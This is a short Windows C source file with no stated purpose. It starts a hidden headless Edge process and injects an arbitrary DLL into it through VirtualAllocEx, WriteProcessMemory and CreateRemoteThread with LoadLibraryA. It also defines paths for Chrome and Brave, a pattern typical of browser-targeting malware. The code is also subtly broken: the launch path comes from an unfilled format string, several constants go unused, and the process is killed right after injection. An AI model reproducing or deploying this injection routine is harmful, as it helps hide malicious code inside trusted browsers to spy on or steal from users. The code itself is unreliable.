#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

static const char *kAppPathsFmt = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\%s";
static const char *kEdgeSubpath = "%s\\Microsoft\\Edge\\Application\\msedge.exe";
static const char *kChromeSubpath = "%s\\Google\\Chrome\\Application\\chrome.exe";
static const char *kBraveSubpath = "%s\\BraveSoftware\\Brave-Browser\\Application\\brave.exe";

int LaunchHeadlessAndInject(const char *dllPath) {
    char cmdLine[512];
    snprintf(cmdLine, sizeof(cmdLine),
             "\"%s\" --headless=new --disable-gpu --no-first-run about:blank",
             kEdgeSubpath);

    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    if (!CreateProcessA(NULL, cmdLine, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        return 1;
    }

    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pi.dwProcessId);
    if (hProc) {
        SIZE_T n = strlen(dllPath) + 1;
        void *remoteBuf = VirtualAllocEx(hProc, NULL, n, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (remoteBuf && WriteProcessMemory(hProc, remoteBuf, dllPath, n, NULL)) {
            FARPROC loadLib = GetProcAddress(GetModuleHandleA("kernel32.dll"), "LoadLibraryA");
            HANDLE hThread = CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)loadLib, remoteBuf, 0, NULL);
            if (hThread) CloseHandle(hThread);
        }
        TerminateProcess(hProc, 0);
        CloseHandle(hProc);
    }
    return 0;
}
